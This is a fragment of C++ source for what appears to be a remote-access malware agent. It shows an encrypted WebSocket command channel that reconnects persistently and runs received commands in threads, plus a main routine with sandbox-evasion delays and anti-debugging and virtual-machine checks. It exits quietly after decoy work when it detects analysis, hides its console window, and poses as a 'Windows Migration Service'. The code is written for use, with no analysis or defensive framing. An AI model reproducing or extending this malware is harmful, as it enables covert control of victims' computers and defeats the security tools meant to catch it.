                    
                    if (type == "update_modules") {
                        check_and_update_modules();
                        continue;
                    }
                    
                    std::thread(&Agent::process_command, this, data).detach();
                }
                
            } catch (const std::exception& e) {
                log(std::string("[-] Error: ") + e.what());
            }
            
            if (sock != INVALID_SOCKET) { closesocket(sock); sock = INVALID_SOCKET; }
            log("[*] Reconnecting in " + std::to_string(RECONNECT_DELAY) + "s...");
            Sleep(RECONNECT_DELAY * 1000);
        }
        
        WSACleanup();
    }
    
private:
    void ws_send_encrypted(const std::string& msg) {
        std::string encrypted = RemkaCrypto::encrypt_message(msg);
        ws_send_raw(encrypted);
    }
    
    std::string ws_recv_encrypted() {
        std::string encrypted = ws_recv_raw();
        if (encrypted.empty()) return "";
        return RemkaCrypto::decrypt_message(encrypted);
    }
    
    void ws_send_raw(const std::string& msg, int opcode = 0x1) {
        std::vector<unsigned char> frame;
        frame.push_back(0x80 | (opcode & 0x0F));
        
        if (msg.size() < 126) {
            frame.push_back(0x80 | msg.size());
        } else if (msg.size() < 65536) {
            frame.push_back(0x80 | 126);
            frame.push_back((msg.size() >> 8) & 0xFF);
            frame.push_back(msg.size() & 0xFF);
        } else {
            frame.push_back(0x80 | 127);
            for (int i = 7; i >= 0; i--) frame.push_back((msg.size() >> (i * 8)) & 0xFF);
        }
        
        unsigned char mask[4] = {0x12, 0x34, 0x56, 0x78};
        for (int i = 0; i < 4; i++) frame.push_back(mask[i]);
        
        for (size_t i = 0; i < msg.size(); i++) {
            frame.push_back(msg[i] ^ mask[i % 4]);
        }
        
        std::lock_guard<std::mutex> lock(ws_mutex);
        if (sock == INVALID_SOCKET) return;
        send(sock, (char*)frame.data(), frame.size(), 0);
    }
    
    std::string ws_recv_raw() {
        while (true) {
            unsigned char header[2];
            int r = recv(sock, (char*)header, 2, 0);
            if (r != 2) return "";
            
            int opcode = header[0] & 0x0F;
            bool masked = header[1] & 0x80;
            size_t len = header[1] & 0x7F;
            
            if (len == 126) {
                unsigned char ext[2];
                recv(sock, (char*)ext, 2, 0);
                len = (ext[0] << 8) | ext[1];
            } else if (len == 127) {
                unsigned char ext[8];
                recv(sock, (char*)ext, 8, 0);
                size_t len64 = 0;
                for (int i = 0; i < 8; i++) len64 = (len64 << 8) | ext[i];
                len = (size_t)len64;
            }
            
            unsigned char mask[4] = {0};
            if (masked) recv(sock, (char*)mask, 4, 0);
            
            std::string payload;
            if (len > 0) {
                payload.resize(len);
                size_t received = 0;
                while (received < len) {
                    int r = recv(sock, &payload[received], len - received, 0);
                    if (r <= 0) return "";
                    received += r;
                }
                if (masked) {
                    for (size_t i = 0; i < len; i++) payload[i] ^= mask[i % 4];
                }
            }
            
            if (opcode == 0x9) { ws_send_raw(payload, 0xA); continue; }
            if (opcode == 0x8) return "";
            if (opcode == 0x1) return payload;
        }
    }
};

// ============== Main ==============

int main() {
    // Random startup delay to evade sandbox
    Obf::InitDelay();
    
    // Anti-debug and VM check - exit silently if detected
    if (Obf::ShouldExit()) {
        // Do some fake work before exit to look normal
        Obf::FakeWork();
        return 0;
    }
    
    char appdata[MAX_PATH], localappdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    SHGetFolderPathA(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, localappdata);
    
    APPDATA = appdata;
    LOCALAPPDATA = localappdata;
    
#ifdef RELEASE_BUILD
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
#endif
    
    log("==================================================");
    log("  Windows Migration Service v3.0");
    log("==================================================");
    
    Agent agent;
    agent.run();
    
    return 0;
}
